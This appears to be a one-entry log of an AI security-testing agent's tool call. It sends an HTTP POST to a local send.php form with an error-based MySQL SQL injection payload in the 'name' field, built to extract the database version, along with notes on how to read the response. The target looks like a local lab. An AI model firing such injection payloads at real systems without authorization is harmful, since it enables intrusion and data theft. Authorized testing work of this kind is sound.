# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, compare with baseline 302/18555; SQL error with XDUPLICATE entry or bigint overflow means error-based works; same 302 means 3rd payload also failed","directly_call_identifier":"error_based_floor_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"name=test' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -\u0026email=test@a.com\u0026subject=1\u0026message=1","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32858/send.php"},"next_movements":[{"content":"完成3种报错payload验证，收口子任务","id":"error_based_result","op":"add"}]}
```

